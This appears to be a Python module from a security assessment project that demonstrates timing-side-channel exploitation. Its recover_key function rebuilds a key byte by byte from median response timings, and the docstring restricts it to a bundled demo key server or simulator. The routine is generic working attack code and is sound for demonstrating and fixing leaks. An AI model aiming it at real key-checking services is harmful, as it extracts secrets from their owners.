"""Impact proof: recover the DEMO key byte by byte from timings.

This runs only against the demo key server shipped in target/ (or the simulator), whose key
is chosen by the user. It exists to show that a measured leak is exploitable, which is what
a safety/security assessor needs to decide on a fix. It does not attack anything else.
"""
from __future__ import annotations

from statistics import median
from typing import Callable

from .sim import KEY_LEN

Oracle = Callable[[bytes], float]


def recover_key(oracle: Oracle, reps: int = 31) -> tuple[bytes, list[float]]:
    """Return (recovered key, per-position margin in cycles between best and runner-up)."""
    known = bytearray()
    margins: list[float] = []
    for pos in range(KEY_LEN):
        scores: list[tuple[float, int]] = []
        for g in range(256):
            guess = bytes(known) + bytes([g]) + bytes(KEY_LEN - pos - 1)
            scores.append((median(oracle(guess) for _ in range(reps)), g))
        scores.sort(reverse=True)
        known.append(scores[0][1])
        margins.append(scores[0][0] - scores[1][0])
    return bytes(known), margins
